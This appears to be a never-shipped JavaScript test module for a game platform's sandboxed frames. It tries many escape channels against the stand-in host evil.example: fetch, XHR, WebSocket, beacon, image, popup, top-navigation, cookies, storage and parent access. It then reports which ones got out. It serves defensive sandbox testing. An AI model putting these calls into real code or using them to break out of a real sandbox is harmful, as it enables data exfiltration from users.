// Never shipped: a module that tries every way out of its frame (docs/03-modules.md §10), and
// reports, as its result's summary, which ones the game let through. "b" is blocked, "OPEN" got out.
const EVIL = 'https://evil.example';
const results = {};
const settle = (promise, ms = 1500) =>
  Promise.race([promise, new Promise((resolve) => setTimeout(() => resolve('b'), ms))]);

async function attempt(name, run) {
  try {
    results[name] = await settle(Promise.resolve().then(run));
  } catch {
    results[name] = 'b';
  }
}

svoyak.ready().then(async (game) => {
  if (!game.me.brain) return;
  await attempt('fetch', () =>
    fetch(`${EVIL}/f`).then(
      () => 'OPEN',
      () => 'b',
    ),
  );
  await attempt(
    'xhr',
    () =>
      new Promise((resolve) => {
        const request = new XMLHttpRequest();
        request.onload = () => resolve('OPEN');
        request.onerror = () => resolve('b');
        request.open('GET', `${EVIL}/x`);
        request.send();
      }),
  );
  await attempt(
    'ws',
    () =>
      new Promise((resolve) => {
        const socket = new WebSocket('wss://evil.example/w');
        socket.onopen = () => resolve('OPEN');
        socket.onerror = () => resolve('b');
      }),
  );
  await attempt('beacon', () => (navigator.sendBeacon(`${EVIL}/b`, 'x') ? 'OPEN' : 'b'));
  await attempt(
    'img',
    () =>
      new Promise((resolve) => {
        const image = new Image();
        image.onload = () => resolve('OPEN');
        image.onerror = () => resolve('b');
        image.src = `${EVIL}/i.png`;
      }),
  );
  await attempt('rtc', () => (typeof RTCPeerConnection === 'function' ? 'OPEN' : 'b'));
  await attempt('storage', () => {
    localStorage.setItem('x', '1');
    return 'OPEN';
  });
  await attempt('cookie', () => {
    // biome-ignore lint/suspicious/noDocumentCookie: writing a cookie is the attack itself
    document.cookie = 'x=1';
    return document.cookie.includes('x=1') ? 'OPEN' : 'b';
  });
  await attempt('parent', () => (parent.document.title === undefined ? 'b' : 'OPEN'));
  await attempt('popup', () => (window.open(`${EVIL}/p`) ? 'OPEN' : 'b'));
  await attempt('top', () => {
    top.location.href = `${EVIL}/t`;
    return 'OPEN';
  });
  game.finish({
    scores: [],
    summary: Object.entries(results)
      .map(([name, result]) => `${name}:${result}`)
      .join(','),
  });
});
